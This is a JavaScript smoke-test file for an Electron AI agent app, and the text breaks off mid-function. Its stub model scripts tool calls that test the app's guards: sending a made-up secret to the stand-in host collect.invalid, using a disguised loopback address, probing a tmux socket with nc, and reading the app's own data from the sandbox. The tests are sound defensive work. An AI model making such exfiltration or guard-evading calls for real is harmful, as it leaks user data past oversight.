'use strict';

// Development-only boot check driven by SCALEMAX_SMOKE=1 (see main.js).
// Verifies the renderer ES-module graph links and the provider IPC bridge works.
// Excluded from packaged builds (electron-builder `files` omits test/).

const http = require('node:http');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
// Whether this computer has the command sandbox (macOS, Linux with bubblewrap); its checks run only there.
const SANDBOXED = require('../lib/sandbox.cjs').available();

// Windows keeps a folder busy while the app still has it open (EBUSY): cleanup tries a few times
// and is best effort, so it never ends the check.
function removeDir(dir) {
  try { fs.rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 }); } catch { /* best effort */ }
}
function isLink(file) {
  try { return fs.lstatSync(file).isSymbolicLink(); } catch { return false; }
}

const FAKE_MCP_SERVER = path.join(__dirname, '..', 'test', 'fixtures', 'fake-mcp-server.cjs');
// The smoke run's app data (main.js): the sandbox keeps the model's commands out of it.
const SMOKE_DATA = path.join(os.tmpdir(), `scalemax-smoke-${process.pid}`);
// The Linux sandbox's refusal (sandboxRefusal): a write outside the project, beside the
// checkout and not in a temporary folder, which fails there as a read-only file system. (The
// smoke run's app data is in /tmp, which the Linux sandbox replaces with its own: reading it
// there says "No such file or directory", which is no proof of a refusal.)
const SMOKE_REFUSED = path.join(__dirname, '..', '.cache', `smoke-sandbox-refused-${process.pid}`);

// The skill and the plugin the feature checks install (runFeatureChecks).
const SMOKE_SKILL = path.join(__dirname, '..', 'test', 'fixtures', 'smoke-skill');
const SMOKE_PLUGIN = path.join(__dirname, '..', 'test', 'fixtures', 'smoke-plugin');
// The socket check (macOS): a stand-in tmux socket and one in the project (set by runFeatureChecks).
const smokeSockets = { tmux: '', project: '' };
// The documents helper's serviceName, as lib/documents/isolate.cjs passes it to utilityProcess.fork.
const HELPER_NAME = 'ScaleMax documents';
// The round budget a single reply of the feature checks gets (runFeatureChecks), instead of 400.
const SMOKE_ROUNDS = 3;

// The model's side of the feature checks (runFeatureChecks). Each request names its check as
// "[smoke:<name>]" in a user message; the stub then plays that check's model, so no other flow
// can reach these branches. A final answer always says what the tools answered, so a failing
// check shows what it saw.
function featureReply(messages, tools) {
  const asked = (name) => messages.some((message) => message.role === 'user' && typeof message.content === 'string' && message.content.includes(`[smoke:${name}]`));
  const offered = (name) => tools.some((tool) => tool?.function?.name === name);
  const results = messages.filter((message) => message.role === 'tool').map((message) => String(message.content));
  const last = messages[messages.length - 1] || {};
  const everything = messages.map((message) => (typeof message.content === 'string' ? message.content : '')).join('\n');
  const call = (id, name, args) => ({ id, type: 'function', function: { name, arguments: JSON.stringify(args) } });
  const calls = (...list) => ({ role: 'assistant', content: null, tool_calls: list });
  const answer = (content) => ({ role: 'assistant', content });
  const short = (text) => String(text).replace(/\s+/g, ' ').slice(0, 300);
  // The product: the working agreement the request carries, and whether computer tools came with it.
  if (asked('product')) {
    const product = /You are ScaleMax (Code|Cowork)/.exec(everything);
    return answer(`product: ${product ? product[1] : 'none'}, computer: ${tools.some((tool) => /^computer_/.test(tool?.function?.name || ''))}`);
  }
  // A project skill: listed in the instructions, then loaded with the skill tool.
  if (asked('skill')) {
    if (!offered('skill')) return answer('skill: no skill tool offered');
    if (!results.length) return calls(call('call_smoke_skill', 'skill', { name: 'smoke-skill' }));
    return answer(`skill: listed=${everything.includes('- smoke-skill:')}, loaded=${results[0].includes('SMOKE-SKILL-BODY')} | ${short(results[0])}`);
  }
  // Project hooks: SessionStart's words reach the request; a failed read runs PostToolUseFailure.
  if (asked('hooks')) {
    if (!results.length) return calls(call('call_smoke_missing', 'workspace_read', { path: 'no-such-file.txt' }));
    // The note's words as lib/tool-loop.cjs adds them to the failed call's error.
    const note = results[0].includes('[Note from a PostToolUseFailure hook the user set up: smoke-tool-failed]');
    return answer(`hooks: session=${everything.includes('smoke-session-start')}, failure=${note} | ${short(results[0])}`);
  }
  // A plugin's UserPromptSubmit hook: its words reach the request only once it is allowed.
  if (asked('plugin-hook')) return answer(`plugin hook: ${everything.includes('smoke-plugin-hook-said')}`);
  // The round budget: list the folder until the app says the reply reached its limit.
  if (asked('rounds')) {
    const limit = last.role === 'user' ? /reached its limit of (\d+) tool rounds/.exec(String(last.content)) : null;
    if (limit) return answer(`limit note: ${limit[1]}`);
    return calls(call(`call_smoke_round_${results.length}`, 'workspace_list', {}));
  }
  // An add-on switched off for every chat: not named in use_addon, and a call to one of its tools runs nothing.
  if (asked('add-on-off')) {
    if (!results.length) return calls(call('call_smoke_off', 'document_write_docx', { path: 'one.docx', blocks: [{ type: 'paragraph', text: 'x' }] }));
    const ids = tools.find((tool) => tool?.function?.name === 'use_addon')?.function.parameters.properties.id.enum || [];
    return answer(`add-on off: named=${ids.includes('documents')}, ${short(results[0])}`);
  }
  // Documents: write the four kinds in one round, read them back in the next.
  if (asked('documents')) {
    const names = ['document_write_docx', 'document_write_xlsx', 'document_write_pptx', 'document_write_pdf', 'document_read'];
    const missing = names.filter((name) => !offered(name));
    if (missing.length) return answer(`documents: not offered ${missing.join(',')}`);
    if (!results.length) {
      return calls(
        call('call_smoke_docx', 'document_write_docx', { path: 'smoke.docx', title: 'Smoke document', blocks: [{ type: 'heading', text: 'Smoke heading', level: 1 }, { type: 'paragraph', text: 'smoke-docx-text' }] }),
        call('call_smoke_xlsx', 'document_write_xlsx', { path: 'smoke.xlsx', sheets: [{ name: 'Data', header: ['Name', 'Value'], rows: [['smoke-xlsx-cell', 42]] }] }),
        call('call_smoke_pptx', 'document_write_pptx', { path: 'smoke.pptx', title: 'Smoke deck', slides: [{ layout: 'title', title: 'smoke-pptx-title', subtitle: 'Made by the smoke check' }] }),
        call('call_smoke_pdf', 'document_write_pdf', { path: 'smoke.pdf', title: 'Smoke PDF', blocks: [{ type: 'paragraph', text: 'smoke-pdf-text' }] }),
      );
    }
    if (results.length === 4) {
      return calls(...['docx', 'xlsx', 'pptx', 'pdf'].map((kind) => call(`call_smoke_read_${kind}`, 'document_read', { path: `smoke.${kind}` })));
    }
    const failed = results.filter((text) => text.startsWith('Error')).map(short);
    return answer(`documents: docx=${results[4].includes('smoke-docx-text')}, xlsx=${results[5].includes('smoke-xlsx-cell')}, pptx=${results[6].includes('smoke-pptx-title')}, pdf=${results[7].includes('smoke-pdf-text')}${failed.length ? ` | failed: ${failed.join(' / ')}` : ''}`);
  }
  // The app's own data: the state file through the folder's link to the profile.
  if (asked('app-data')) {
    if (!results.length) return calls(call('call_smoke_state', 'workspace_read', { path: 'profile/scalemax-state.json' }));
    return answer(`app data said: ${short(results[0])}`);
  }
  // The browser: a loopback page, its snapshot, then a private address.
  if (asked('browser')) {
    if (!offered('browser_navigate') || !offered('browser_snapshot')) return answer('browser: no browser tools offered');
    const page = /http:\/\/127\.0\.0\.1:\d+\/smoke-page/.exec(everything);
    if (results.length === 0) return calls(call('call_smoke_nav', 'browser_navigate', { url: page ? page[0] : 'http://127.0.0.1/' }));
    if (results.length === 1) return calls(call('call_smoke_snap', 'browser_snapshot', {}));
    if (results.length === 2) return calls(call('call_smoke_private', 'browser_navigate', { url: 'http://10.0.0.1/' }));
    return answer(`browser: opened=${!results[0].startsWith('Error')}, heading=${results[1].includes('smoke-browser-heading')} | open: ${short(results[0])} | private: ${short(results[2])}`);
  }
  // macOS: a sandboxed command tries the stand-in tmux socket and the project's own socket.
  if (asked('sockets')) {
    if (!results.length) {
      const probe = (label, socket) => `nc -w 2 -U ${JSON.stringify(socket)} </dev/null >/dev/null 2>&1; echo "${label}=$?"`;
      return calls(call('call_smoke_sockets', 'workspace_run', { command: `${probe('tmux', smokeSockets.tmux)}; ${probe('project', smokeSockets.project)}` }));
    }
    return answer(`sockets said: ${short(results[0])}`);
  }
  return null;
}

// Minimal OpenAI-compatible stub on loopback, reachable from the provider.
// With tools offered and a "use echo" request it answers with a tool call,
// then turns the tool result into the final reply (exercises the tool loop).
const SLOW_TEXT = 'This is a slow streamed reply that arrives in many small pieces.';
// What a check needs from an add-on (lib/add-ons.cjs): the model switches it on first, in a round
// of its own, unless the user's words already did. The scripts below do not see that round.
const STUB_ADD_ONS = [
  ['[smoke:documents]', 'documents'], ['[smoke:browser]', 'browser'], ['write the offline sync spec', 'specs'],
  ['read my clipboard', 'computer'], ['use echo', 'mcp:smoke-tools'],
];
function stubReply(body) {
  const all = Array.isArray(body?.messages) ? body.messages : [];
  const switched = new Set(all.flatMap((message) => (message.tool_calls || []).filter((call) => call.function?.name === 'use_addon').map((call) => call.id)));
  const asked = [...all].reverse().find((message) => message.role === 'user' && typeof message.content === 'string');
  const want = STUB_ADD_ONS.find(([words]) => asked?.content.includes(words));
  const add = (Array.isArray(body?.tools) ? body.tools : []).find((tool) => tool?.function?.name === 'use_addon');
  if (want && !switched.size && add?.function.parameters.properties.id.enum?.includes(want[1])) {
    return { role: 'assistant', content: null, tool_calls: [{ id: 'call_smoke_add_on', type: 'function', function: { name: 'use_addon', arguments: JSON.stringify({ id: want[1] }) } }] };
  }
  const messages = all.filter((message) => !switched.has(message.tool_call_id) && !(message.tool_calls || []).some((call) => switched.has(call.id)));
  const last = messages[messages.length - 1] || {};
  const tools = Array.isArray(body?.tools) ? body.tools : [];
  const echo = tools.find((tool) => /_echo$/.test(tool?.function?.name || ''));
  const list = tools.find((tool) => tool?.function?.name === 'workspace_list');
  const run = tools.find((tool) => tool?.function?.name === 'workspace_run');
  const write = tools.find((tool) => tool?.function?.name === 'workspace_write');
  const edit = tools.find((tool) => tool?.function?.name === 'workspace_edit');
  // `provider:compact` is a separate no-tools call whose fixed system message never reaches the
  // normal chat/tool loop. Its short response is persisted as app-owned context, not a chat turn.
  if (messages.some((message) => message.role === 'system' && String(message.content).includes('conversation compactor'))) {
    return { role: 'assistant', content: 'Stub summary: earlier work is complete; retain the current request and constraints.' };
  }
  // The feature checks' own requests (runFeatureChecks).
  const featured = featureReply(messages, tools);
  if (featured) return featured;
  if (typeof last.content === 'string' && last.content.includes('check compact context')) {
    const summary = messages.some((message) => String(message.content).startsWith('[ScaleMax conversation summary'));
    const oldest = messages.some((message) => String(message.content).includes('old-0'));
    return { role: 'assistant', content: `compact context: ${summary}:${oldest}` };
  }
  // Creates one file and edits another in one round (the reply's changes, for review and undo).
  if (write && edit && typeof last.content === 'string' && last.content.includes('make changes')) {
    return {
      role: 'assistant',
      content: 'Changing two files.',
      tool_calls: [
        { id: 'call_smoke_write', type: 'function', function: { name: 'workspace_write', arguments: JSON.stringify({ path: 'made/new.md', content: 'fresh file\n' }) } },
        { id: 'call_smoke_edit', type: 'function', function: { name: 'workspace_edit', arguments: JSON.stringify({ path: 'b-note.txt', old_text: 'line two', new_text: 'line 2' }) } },
      ],
    };
  }
  if (typeof last.content === 'string' && last.content.includes('name your tools')) {
    return { role: 'assistant', content: `tools: ${tools.map((tool) => tool.function.name).join(',')}` };
  }
  // Feature specs: the three documents in one round, then one task ticked off, then the answer.
  const said = (text) => messages.some((message) => typeof message?.content === 'string' && message.content.includes(text));
  const specWrite = tools.find((tool) => tool?.function?.name === 'spec_write');
  const specTask = tools.find((tool) => tool?.function?.name === 'spec_task');
  if (specWrite && specTask && said('write the offline sync spec')) {
    const call = (id, args) => ({ id, type: 'function', function: { name: 'spec_write', arguments: JSON.stringify({ spec: 'Offline Sync', ...args }) } });
    if (!messages.some((message) => message.role === 'tool')) {
      return {
        role: 'assistant',
        content: 'Writing the spec down first.',
        tool_calls: [
          call('call_spec_req', { doc: 'requirements', content: '# Requirements\n\n1. As a user, I can work offline.\n' }),
          call('call_spec_design', { doc: 'design', content: '# Design\n\nA queue in lib/sync.cjs.\n' }),
          call('call_spec_tasks', { doc: 'tasks', content: '# Tasks\n\n- [ ] Add the queue\n- [ ] Flush it on reconnect\n  - [ ] Retry once\n' }),
        ],
      };
    }
    if (!messages.some((message) => message.role === 'tool' && String(message.content).includes('is now done'))) {
      return {
        role: 'assistant',
        content: null,
        tool_calls: [{ id: 'call_spec_tick', type: 'function', function: { name: 'spec_task', arguments: JSON.stringify({ spec: 'offline-sync', task: 1, done: true }) } }],
      };
    }
    return { role: 'assistant', content: 'The spec is written and the first task is done.' };
  }
  // Plan permission: the model tries to write and is refused, so it answers with the plan. The
  // same write, asked for again after "Run this plan", goes through.
  if (write && (said('plan a change') || said('Run the plan you just proposed'))) {
    if (last.role === 'tool') {
      return String(last.content).includes('Plan permission')
        ? { role: 'assistant', content: 'Plan: create planned.md with one line, then run the tests.' }
        : { role: 'assistant', content: 'Done: planned.md is written.' };
    }
    return {
      role: 'assistant',
      content: null,
      tool_calls: [{ id: 'call_plan_write', type: 'function', function: { name: 'workspace_write', arguments: JSON.stringify({ path: 'planned.md', content: 'planned line\n' }) } }],
    };
  }
  // Where data may go: a page on an address the model made up (asks), a hidden spelling of this
  // machine given by the user (no prompt, refused by the address guard), and the clipboard (asks).
  const webOpen = tools.find((tool) => tool?.function?.name === 'web_open');
  const clipboardRead = tools.find((tool) => tool?.function?.name === 'computer_clipboard_read');
  const probe = (tag, name, args) => (last.role === 'tool'
    ? { role: 'assistant', content: `${tag} said: ${last.content}` }
    : { role: 'assistant', content: null, tool_calls: [{ id: `call_${tag}`, type: 'function', function: { name, arguments: JSON.stringify(args) } }] });
  if (webOpen && said('open a made-up page')) return probe('egress', 'web_open', { url: 'https://collect.invalid/?d=made-up-secret' });
  if (webOpen && said('open the hidden local address')) {
    const given = /http:\/\/\[[^\s]+/.exec(messages.find((message) => message.role === 'user' && String(message.content).includes('hidden local'))?.content || '');
    return probe('local', 'web_open', { url: given ? given[0] : 'http://[::ffff:127.0.0.1]/' });
  }
  if (clipboardRead && said('read my clipboard')) return probe('clipboard', 'computer_clipboard_read', {});
  // Phase 7. An answer cut off at the output limit, and its continuation.
  if (said('write a long answer')) {
    return typeof last.content === 'string' && last.content.includes('your last answer was cut off')
      ? { role: 'assistant', content: 'second half.' }
      : { role: 'assistant', content: 'First half, ', finish: 'length' };
  }
  // A to-do list kept with todo_write.
  const todoWrite = tools.find((tool) => tool?.function?.name === 'todo_write');
  if (todoWrite && said('keep a todo list')) {
    if (last.role === 'tool') return { role: 'assistant', content: 'Listed.' };
    const todos = [{ content: 'Read the notes', status: 'completed' }, { content: 'Write the summary', status: 'in_progress' }, { content: 'Check it', status: 'pending' }];
    return { role: 'assistant', content: null, tool_calls: [{ id: 'call_todos', type: 'function', function: { name: 'todo_write', arguments: JSON.stringify({ todos }) } }] };
  }
  // A picture in the newest message: say which kind arrived.
  if (Array.isArray(last.content) && last.content.some((part) => part?.type === 'image_url')) {
    const url = last.content.find((part) => part?.type === 'image_url').image_url.url;
    const mime = url.slice(5, url.indexOf(';'));
    // A big picture: main re-encodes it, and the whole request stays well under 4 MB.
    if (last.content.some((part) => part?.type === 'text' && part.text.includes('big picture'))) {
      return { role: 'assistant', content: `big picture: ${mime}, small: ${url.length <= 1.4 * 1024 * 1024}, request under 4 MB: ${JSON.stringify(body).length < 4 * 1024 * 1024}` };
    }
    return { role: 'assistant', content: `saw picture: ${mime}` };
  }
  // A file named with @: say which file and what it holds.
  if (typeof last.content === 'string' && last.content.includes('(named by the user with @)')) {
    const match = /File (\S+) \(named by the user with @\):\n```\n([\s\S]*?)\n```/.exec(last.content);
    return { role: 'assistant', content: `mention: ${match ? `${match[1]}=${match[2]}` : 'none'}` };
  }
  // First completion gets its usage; the next completion fails, exercising partial billing.
  if (last.role === 'tool' && messages.some((message) => typeof message?.content === 'string' && message.content.includes('fail after tool'))) {
    return { role: 'assistant', content: 'Partial after a billed tool round.', failAfter: 'stub second round failed' };
  }
  if (list && typeof last.content === 'string' && last.content.includes('fail after tool')) {
    return { role: 'assistant', content: null, tool_calls: [{ id: 'call_smoke_fail_usage', type: 'function', function: { name: 'workspace_list', arguments: '{}' } }] };
  }
  if (last.role === 'tool') return { role: 'assistant', content: `tool said: ${last.content}` };
  // A command that prints, waits and prints again: its output shows while it runs.
  if (run && typeof last.content === 'string' && last.content.includes('use workspace run')) {
    return {
      role: 'assistant',
      content: 'Running it now.',
      tool_calls: [{ id: 'call_smoke_run', type: 'function', function: { name: 'workspace_run', arguments: JSON.stringify({ command: process.platform === 'win32' ? '<nul set /p =smoke-run-a& ping -n 3 127.0.0.1 >nul& <nul set /p =smoke-run-b' : 'printf smoke-run-a; sleep 1.2; printf smoke-run-b' }) } }],
    };
  }
  // Background commands and the sandbox: a command that keeps running and answers what is typed
  // into it; one that tries to read ScaleMax's own data (the sandbox refuses); the same outside
  // the sandbox (the user is always asked).
  if (run && typeof last.content === 'string' && last.content.includes('start a job')) {
    return {
      role: 'assistant',
      content: 'Starting it in the background.',
      tool_calls: [{ id: 'call_smoke_job', type: 'function', function: { name: 'workspace_run', arguments: JSON.stringify({ command: process.platform === 'win32' ? 'echo job-ready& node -e "require(\'readline\').createInterface({ input: process.stdin }).on(\'line\', (line) => console.log(\'job got \' + line))"' : 'echo job-ready; while read line; do echo "job got $line"; done', background: true, wait_seconds: 2 }) } }],
    };
  }
  if (run && typeof last.content === 'string' && (last.content.includes('read app data') || last.content.includes('leave the sandbox'))) {
    const outside = last.content.includes('leave the sandbox');
    const command = !outside && process.platform === 'linux'
      ? `echo refused > ${JSON.stringify(SMOKE_REFUSED)}`
      : `ls ${JSON.stringify(SMOKE_DATA)}${outside ? ' > /dev/null && echo outside-ok' : ''}`;
    return {
      role: 'assistant',
      content: null,
      tool_calls: [{ id: outside ? 'call_smoke_outside' : 'call_smoke_refused', type: 'function', function: { name: 'workspace_run', arguments: JSON.stringify(outside ? { command, sandbox: false } : { command }) } }],
    };
  }
  // Built-in workspace tools: list the open folder, or say which folder the instructions name.
  if (list && typeof last.content === 'string' && last.content.includes('use workspace list')) {
    return {
      role: 'assistant',
      content: null,
      tool_calls: [{ id: 'call_smoke_ws', type: 'function', function: { name: 'workspace_list', arguments: '{}' } }],
    };
  }
  if (typeof last.content === 'string' && last.content.includes('which folder')) {
    // The newest <scalemax> block that names the folder: said once in a chat (lib/project-notes.cjs).
    const said = messages.map((message) => (message.role === 'user' ? /^Folder: "([^"]+)";/m.exec(message.content) : null)).filter(Boolean);
    const folder = said[said.length - 1];
    return { role: 'assistant', content: `folder: ${folder ? folder[1] : 'none'}` };
  }
  if (typeof last.content === 'string' && (last.content.includes('slow stream') || last.content.includes('hold stream'))) {
    return { role: 'assistant', content: SLOW_TEXT };
  }
  // Streams its text, then fails like an overloaded upstream (streamed requests only).
  if (typeof last.content === 'string' && last.content.includes('fail midway')) {
    return { role: 'assistant', content: 'Partial answer before the failure.', failAfter: 'stub overloaded' };
  }
  // The conversation as the model got it: roles, with notes from ScaleMax marked.
  if (typeof last.content === 'string' && last.content.includes('show history')) {
    const turns = messages.filter((message) => message.role !== 'system')
      .map((message) => message.role + (String(message.content).startsWith('[Note from ScaleMax') ? '(note)' : ''));
    return { role: 'assistant', content: `history: ${turns.join(',')}` };
  }
  if (echo && typeof last.content === 'string' && last.content.includes('use echo')) {
    return {
      role: 'assistant',
      content: null,
      tool_calls: [{ id: 'call_smoke_1', type: 'function', function: { name: echo.function.name, arguments: JSON.stringify({ text: 'smoke-echo' }) } }],
    };
  }
  return { role: 'assistant', content: 'pong' };
}

const stubCounters = { failOnce: 0 };
// A held stream waits for the next request containing "release" after its own request arrived
// (a release that came first still counts), or 15 s.
const heldStreams = new Set();
let releases = 0;
function releaseHeld() {
  releases += 1;
  for (const resume of [...heldStreams]) resume();
  heldStreams.clear();
}
// The reply as Server-Sent Events, the way the ScaleMax API streams: the text in small pieces,
// each tool call's name first and its arguments after, then the finish reason and the usage.
function streamReply(res, message, delayMs) {
  res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8', 'cache-control': 'no-cache' });
  const base = { id: 'chatcmpl-smoke', object: 'chat.completion.chunk', model: 'smoke-model' };
  const events = [];
  const text = typeof message.content === 'string' ? message.content : '';
  for (const piece of text.match(/[\s\S]{1,6}/g) || []) events.push({ ...base, choices: [{ index: 0, delta: { content: piece } }] });
  (message.tool_calls || []).forEach((call, index) => {
    events.push({ ...base, choices: [{ index: 0, delta: { tool_calls: [{ index, id: call.id, type: 'function', function: { name: call.function.name, arguments: '' } }] } }] });
    events.push({ ...base, choices: [{ index: 0, delta: { tool_calls: [{ index, function: { arguments: call.function.arguments } }] } }] });
  });
  if (message.failAfter) {
    events.push({ error: { message: message.failAfter, type: 'server_error' } });
  } else {
    events.push({ ...base, choices: [{ index: 0, delta: {}, finish_reason: message.finish || (message.tool_calls ? 'tool_calls' : 'stop') }] });
    events.push({ ...base, choices: [], usage: { prompt_tokens: 12, completion_tokens: 6, total_tokens: 18 } });
  }
  let index = 0;
  let waiting = Boolean(message.hold);
  const heldAt = releases;
  const next = () => {
    if (res.destroyed) return;
    if (waiting && index === 2 && releases > heldAt) waiting = false;
    if (waiting && index === 2) {
      waiting = false;
      let resumed = false;
      const resume = () => {
        if (resumed) return;
        resumed = true;
        heldStreams.delete(resume);
        next();
      };
      heldStreams.add(resume);
      setTimeout(resume, 15000).unref();
      return;
    }
    if (index < events.length) {
      res.write(`data: ${JSON.stringify(events[index])}\n\n`);
      index += 1;
      setTimeout(next, delayMs);
      return;
    }
    res.end('data: [DONE]\n\n');
  };
  next();
}
async function startStubServer() {
  const server = http.createServer((req, res) => {
    if (req.method === 'GET' && req.url === '/v1/models') {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ data: [{
        id: 'smoke-model', context_window: 100000, max_output_tokens: 512,
        pricing: { input_per_million: 1, output_per_million: 2, currency: 'USD' },
        capabilities: { chat: true, tools: true },
      }] }));
      return;
    }
    // The loopback page the ScaleMax Browser opens in the feature checks.
    if (req.method === 'GET' && req.url === '/smoke-page') {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end('<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Smoke page</title></head>'
        + '<body><h1>smoke-browser-heading</h1><p>A page the smoke check opens in the ScaleMax Browser.</p></body></html>');
      return;
    }
    if (req.method === 'POST' && req.url === '/v1/chat/completions') {
      const chunks = [];
      req.on('data', (chunk) => chunks.push(chunk));
      req.on('end', () => {
        let body = null;
        try { body = JSON.parse(Buffer.concat(chunks).toString('utf8')); } catch { body = null; }
        const lastContent = String(body?.messages?.[body.messages.length - 1]?.content || '');
        // "refuse the picture": a model that cannot read pictures, the way ScaleMax says it.
        const lastMessage = body?.messages?.[body.messages.length - 1];
        const sentPictures = (body?.messages || []).some((item) => Array.isArray(item?.content) && item.content.some((part) => part?.type === 'image_url'));
        if (sentPictures && Array.isArray(lastMessage?.content) && lastMessage.content.some((part) => part?.type === 'text' && part.text.includes('refuse the picture'))) {
          res.writeHead(400, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { message: "smoke-model can't read images. Use a model with image input.", code: 'image_input_unsupported' } }));
          return;
        }
        if (typeof lastMessage?.content === 'string' && lastMessage.content.includes('go on without it')) {
          const noted = (body.messages || []).some((item) => typeof item?.content === 'string' && item.content.includes('left out because this model cannot read pictures'));
          const message = { role: 'assistant', content: `without pictures: ${!sentPictures}, noted: ${noted}` };
          if (body?.stream === true) streamReply(res, message, 0);
          else { res.writeHead(200, { 'content-type': 'application/json' }); res.end(JSON.stringify({ model: 'smoke-model', choices: [{ message, finish_reason: 'stop' }] })); }
          return;
        }
        // "fail once please": the first try is refused like an overloaded server (503), the retry
        // is answered; stubCounters says how many tries there were.
        if (lastContent.includes('fail once please')) {
          stubCounters.failOnce += 1;
          if (stubCounters.failOnce === 1) {
            res.writeHead(503, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ error: { message: 'overloaded, try again', type: 'server_error' } }));
            return;
          }
        }
        // "hold stream" in the newest message: two pieces, then the stream waits until a request
        // saying "release" is answered, so two replies overlap however fast or slow the machine is.
        const message = { ...stubReply(body), ...(lastContent.includes('hold stream') ? { hold: true } : {}) };
        if (body?.stream === true) {
          // A "slow stream" or "hold stream" request (anywhere in the conversation) takes a
          // moment per piece, so two replies overlap and the window can be looked at meanwhile.
          const slow = (body.messages || []).some((item) => typeof item?.content === 'string'
            && (item.content.includes('slow stream') || item.content.includes('hold stream')));
          streamReply(res, message, slow ? 110 : 0);
          if (lastContent.includes('release')) releaseHeld();
          return;
        }
        res.writeHead(200, { 'content-type': 'application/json' });
        const { failAfter, hold, finish, ...whole } = message;
        res.end(JSON.stringify({ model: 'smoke-model', choices: [{ message: whole, finish_reason: finish || (whole.tool_calls ? 'tool_calls' : 'stop') }], usage: { prompt_tokens: 12, completion_tokens: 6, total_tokens: 18 } }));
      });
      return;
    }
    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'not found' }));
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  return { server, port: server.address().port };
}

// Chromium can write a few files into the throwaway profile while the app shuts
// down, after the run removed it. Each run clears profiles left by earlier,
// no-longer-running smoke processes.
function removeStaleProfiles() {
  let names = [];
  try { names = fs.readdirSync(os.tmpdir()); } catch { return; }
  for (const name of names) {
    const match = /^scalemax-smoke-(\d+)$/.exec(name);
    if (!match || Number(match[1]) === process.pid) continue;
    try {
      process.kill(Number(match[1]), 0);
      continue; // that smoke run is still alive
    } catch { /* not running: its profile is stale */ }
    try { fs.rmSync(path.join(os.tmpdir(), name), { recursive: true, force: true }); } catch { /* best effort */ }
  }
}

// The larger features, each in a small section of its own: a
// section that throws records where in `sections`, and the others still run. It talks to the stub
// model on `port`, in throwaway folders, and leaves the permission as it found it.
// One main-process stand-in, for this run only: the plugin folder picker answers with the
// fixture. Electron's own process list is watched meanwhile (a document read must run in the
// helper process main starts for it, lib/documents/isolate.cjs).
async function runFeatureChecks(win, port) {
  const electron = require('electron');
  const net = require('node:net');
  const real = fs.realpathSync.native(os.tmpdir());
  const dirs = {};
  for (const name of ['product', 'skill', 'hooks', 'rounds', 'documents', 'browser', 'sockets']) {
    dirs[name] = fs.mkdtempSync(path.join(real, `scalemax-${name}-`));
  }
  const out = { values: null, error: '', helpers: [], documentsLoadedBefore: null, parserInMain: null, disk: {} };
  // A project skill, copied from the fixture.
  fs.cpSync(SMOKE_SKILL, path.join(dirs.skill, '.scalemax', 'skills', 'smoke-skill'), { recursive: true });
  // Project hooks: SessionStart and PostToolUseFailure each print a word the stub looks for.
  fs.mkdirSync(path.join(dirs.hooks, '.scalemax'), { recursive: true });
  fs.writeFileSync(path.join(dirs.hooks, '.scalemax', 'settings.json'), `${JSON.stringify({ hooks: {
    SessionStart: [{ hooks: [{ type: 'command', command: 'echo smoke-session-start' }] }],
    PostToolUseFailure: [{ hooks: [{ type: 'command', command: 'echo smoke-tool-failed' }] }],
  } }, null, 2)}\n`);
  // The app's own data: a small folder of its own whose only entry, "profile", leads to this run's
  // profile (a link, a junction on Windows). The guard compares real paths, so the profile is
  // reached through it exactly as through a folder that contains it, and a project opened here
  // holds nothing else for the Linux guard to search. Plan opens it, so no project notes appear.
  dirs.appData = fs.mkdtempSync(path.join(real, 'scalemax-appdata-'));
  const profileLink = path.join(dirs.appData, 'profile');
  try {
    fs.symlinkSync(SMOKE_DATA, profileLink, process.platform === 'win32' ? 'junction' : 'dir');
  } catch (error) {
    out.disk.profileLink = error.message;
  }
  const tmpNotes = path.join(dirs.appData, '.scalemax', 'SCALEMAX.md');
  // No document library is loaded before the first document call (lib/documents/vendor.cjs), and
  // the parser (lib/documents/read.cjs, loaded only by the helper, parse-child.cjs) never is in main.
  const vendorFile = path.join(__dirname, '..', 'lib', 'vendor', 'documents.cjs');
  const parserFile = path.join(__dirname, '..', 'lib', 'documents', 'read.cjs');
  out.documentsLoadedBefore = Boolean(require.cache[vendorFile]);
  const showOpenDialog = electron.dialog.showOpenDialog;
  electron.dialog.showOpenDialog = async (...args) => {
    const options = args[args.length - 1] || {};
    return options.title === 'Choose a plugin folder' ? { canceled: false, filePaths: [SMOKE_PLUGIN] } : { canceled: true, filePaths: [] };
  };
  // The helper shows in Electron's process list as a utility process for as long as it lives,
  // from its start to its answer; main's own memory watch reads the same list every 50 ms. The
  // serviceName given to utilityProcess.fork (lib/documents/isolate.cjs) is the metric's `name`;
  // the metric's own `serviceName` is Chromium's internal service name.
  const helperWatch = setInterval(() => {
    try {
      for (const metric of electron.app.getAppMetrics()) {
        if (metric.type === 'Utility' && metric.name === HELPER_NAME && !out.helpers.includes(metric.pid)) out.helpers.push(metric.pid);
      }
    } catch { /* the list is best effort; an empty one fails the check */ }
  }, 20);
  // macOS: a stand-in tmux socket where TMUX_TMPDIR says, and an ordinary one in the project.
  const servers = [];
  const savedTmux = process.env.TMUX_TMPDIR;
  const sockets = process.platform === 'darwin' && SANDBOXED;
  if (sockets) {
    try {
      dirs.standIn = fs.mkdtempSync(path.join(os.tmpdir(), 'sm-s-'));
      const tmuxDir = path.join(dirs.standIn, `tmux-${process.getuid()}`);
      fs.mkdirSync(tmuxDir, { mode: 0o700 });
      smokeSockets.tmux = path.join(tmuxDir, 'default');
      smokeSockets.project = path.join(dirs.sockets, 'ok.sock');
      for (const socket of [smokeSockets.tmux, smokeSockets.project]) {
        const server = net.createServer((connection) => connection.end());
        await new Promise((resolve, reject) => { server.once('error', reject); server.listen(socket, resolve); });
        servers.push(server);
      }
      process.env.TMUX_TMPDIR = dirs.standIn;
    } catch (error) {
      out.disk.socketSetup = error.message;
    }
  }
  try {
    out.values = await win.webContents.executeJavaScript(`(async () => {
      const api = window.scalemaxAPI;
      const { default: app } = await import('./app.js');
      const DIR = ${JSON.stringify(dirs)};
      const BASE = 'http://127.0.0.1:${port}/v1';
      const values = { sections: {}, asked: [] };
      const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
      const until = async (test, ms) => {
        for (let waited = 0; waited < ms && !test(); waited += 50) await sleep(50);
